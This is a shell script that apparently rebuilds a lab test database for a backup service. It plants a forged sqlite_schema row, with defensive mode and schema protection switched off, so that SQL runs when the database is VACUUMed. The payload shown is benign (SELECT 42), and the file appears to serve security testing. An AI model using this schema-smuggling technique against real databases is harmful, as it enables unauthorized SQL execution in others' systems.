#!/bin/sh
# Rebuild lab/tests/benign_smuggle.db from scratch.
#
# Usage:  SQLITE3=/path/to/sqlite3 ./make_benign_db.sh [out.db]
# Default SQLITE3: /tmp/sqlite/amal354/sqlite3_354 (SQLite 3.54.0 shell built in /tmp)
#
# The DB is the benign SQL-smuggling test file for backupd's VACUUM:
#   - a VIEW named pwn exists in main;
#   - a fake sqlite_schema row (type=table, name=tbl_name=pwn, rootpage=2)
#     has sql = "CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v".
# On a fresh connection the schema loads fine (IF NOT EXISTS + existing view).
# During VACUUM main INTO <out>, the destination schema has no pwn yet, so the
# table is created and SELECT 42 runs: the compacted copy holds pwn(v) = 42.
# A junk table filled then deleted leaves 4 free pages out of 7 (ratio 0.571),
# above the 0.30 threshold used by the iCloud compaction path.
set -eu
S="${SQLITE3:-/tmp/sqlite/amal354/sqlite3_354}"
OUT="${1:-benign_smuggle.db}"
rm -f "$OUT"

"$S" "$OUT" "CREATE VIEW pwn AS SELECT 1 AS z;
CREATE TABLE victim(x); INSERT INTO victim VALUES(5);
CREATE TABLE junk(x);
INSERT INTO junk(x) VALUES (zeroblob(3800)),(zeroblob(3800)),(zeroblob(3800)),(zeroblob(3800));
DELETE FROM junk;"

# .dbconfig defensive off is needed by the 3.54 shell to modify sqlite_schema.
printf '%s\n' \
  '.dbconfig defensive off' \
  'PRAGMA writable_schema=ON;' \
  "INSERT INTO sqlite_schema(type,name,tbl_name,rootpage,sql) VALUES('table','pwn','pwn',2,'CREATE TABLE IF NOT EXISTS pwn AS SELECT 42 AS v');" \
  | "$S" "$OUT"

echo "built $OUT"
"$S" "$OUT" "PRAGMA page_count; PRAGMA freelist_count;"
sha256sum "$OUT" 2>/dev/null || shasum -a 256 "$OUT"
echo "expected sha256: d6b00a42790af5ebd65910669d36f43e343b44e22793db575043a99a3f7e16ce"
